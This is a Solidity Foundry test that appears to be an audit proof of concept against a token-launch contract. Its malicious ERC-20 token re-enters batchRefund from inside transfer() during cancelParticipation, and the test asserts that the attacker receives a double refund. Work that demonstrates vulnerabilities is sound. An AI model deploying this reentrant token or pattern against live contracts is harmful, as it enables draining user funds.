// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract MaliciousToken_441_L04_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    address public launch;
    bytes32 public groupId;
    bytes32 public participationId;
    bool public reentryEnabled;
    bool public reentrySuccess;

    function decimals() external pure returns (uint8) {
        return 18;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function configureReentry(address _launch, bytes32 _groupId, bytes32 _participationId) external {
        launch = _launch;
        groupId = _groupId;
        participationId = _participationId;
        reentryEnabled = true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;

        if (reentryEnabled) {
            reentryEnabled = false;
            _tryReenter();
        }
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function _tryReenter() internal {
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = participationId;

        // Make the launch group COMPLETED so batchRefund's status gate passes.
        launch.call(
            abi.encodeWithSelector(
                Launch.setLaunchGroupStatus.selector,
                groupId,
                LaunchGroupStatus.COMPLETED
            )
        );

        // Attempt the reentrant batchRefund while cancelParticipation is still executing.
        (bool ok,) = launch.call(
            abi.encodeWithSelector(Launch.batchRefund.selector, groupId, ids)
        );
        reentrySuccess = ok;
    }
}

contract Exploit_441_L04_r1 is ExhibitHarness {
    MaliciousToken_441_L04_r1 internal token;
    address internal attacker = address(0xA11CE);
    bytes32 internal groupId = "maliciousGroup";
    bytes32 internal participationId = "maliciousPart";
    uint256 internal constant AMOUNT = 1000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(attacker);
        _protocol(address(launch));

        token = new MaliciousToken_441_L04_r1();
        _attacker(address(token));
        _measureToken(address(token));

        _setupGroup();
        _setupParticipation();
        _enableReentry();
        _attack();
    }

    function _setupGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            maxTokenAllocation: 10000e18,
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(groupId, address(token), cfg, settings);

        vm.startPrank(admin.addr);
        launch.grantRole(keccak256("MANAGER_ROLE"), address(token));
        launch.grantRole(keccak256("OPERATOR_ROLE"), address(token));
        vm.stopPrank();
    }

    function _setupParticipation() private {
        token.mint(attacker, AMOUNT);

        vm.prank(attacker);
        token.approve(address(launch), AMOUNT);

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: participationId,
            userId: bytes32(uint256(1)),
            userAddress: attacker,
            tokenAmount: AMOUNT,
            currency: address(token),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        launch.participate(req, sig);
    }

    function _enableReentry() private {
        token.configureReentry(address(launch), groupId, participationId);
    }

    function _attack() private {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: participationId,
            userId: bytes32(uint256(1)),
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        launch.cancelParticipation(req, sig);

        assertTrue(token.reentrySuccess(), "reentrant batchRefund did not succeed");
        assertEq(token.balanceOf(attacker), AMOUNT * 2, "no double refund");
    }
}
